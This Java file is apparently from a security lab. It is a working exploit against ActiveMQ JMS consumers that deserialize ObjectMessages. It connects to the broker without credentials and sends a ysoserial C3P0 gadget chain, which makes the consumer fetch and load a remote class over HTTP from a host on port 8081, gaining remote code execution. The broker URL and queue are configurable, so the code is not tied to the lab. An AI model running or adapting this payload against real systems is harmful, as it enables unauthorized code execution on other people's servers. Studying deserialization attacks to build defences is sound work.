package lab.attacker;

import org.apache.activemq.ActiveMQConnectionFactory;

import javax.jms.Connection;
import javax.jms.Destination;
import javax.jms.MessageProducer;
import javax.jms.ObjectMessage;
import javax.jms.Session;


/**
 * The "attacker with network access to the broker".
 *
 * Connects anonymously (no credentials — mirroring a consumer that calls
 * createConnection() with no user/pass, which implies the broker accepts
 * unauthenticated producers) and publishes a single malicious ObjectMessage
 * to the same queue the object-message listener consumes (AppQueue).
 *
 * Unlike Attacker.java, this version needs NO gadget class on the consumer:
 * it builds a ysoserial C3P0 chain that makes the consumer fetch and load a
 * remote class over HTTP during deserialization -> RCE.
 */
public class AttackerC3P0 {
    public static void main(String[] args) throws Exception {
        String brokerUrl = System.getenv().getOrDefault("BROKER_URL", "tcp://localhost:61616");
        String queue     = System.getenv().getOrDefault("QUEUE", "AppQueue");
        String marker    = args.length > 0 ? args[0] : "deser-poc";

        ActiveMQConnectionFactory factory = new ActiveMQConnectionFactory(brokerUrl);
        factory.setTrustAllPackages(true); // producer side only serializes; needed to send arbitrary class

        Connection connection = factory.createConnection();
        connection.start();
        Session session = connection.createSession(false, Session.AUTO_ACKNOWLEDGE);
        Destination destination = session.createQueue(queue);
        MessageProducer producer = session.createProducer(destination);

        Class<?> gadgetClass = Class.forName("ysoserial.payloads.C3P0");
        Object payloadObject = gadgetClass.getDeclaredConstructor().newInstance();
        // Use ysoserial's reflection API to set the command/URL for the gadget.
        Object c3p0Payload = ((ysoserial.payloads.ObjectPayload) payloadObject).getObject("http://host.docker.internal:8081/:deserlab.Exploit");

        ObjectMessage message = session.createObjectMessage();
        message.setObject((java.io.Serializable) c3p0Payload);


        System.out.println("[attacker] connected anonymously to " + brokerUrl);
        System.out.println("[attacker] publishing malicious ObjectMessage (ysoserial C3P0 chain) to queue '" + queue + "'");
        producer.send(message);
        System.out.println("[attacker] payload sent. The consumer's getObject() will now deserialize it.");

        session.close();
        connection.close();
    }
}
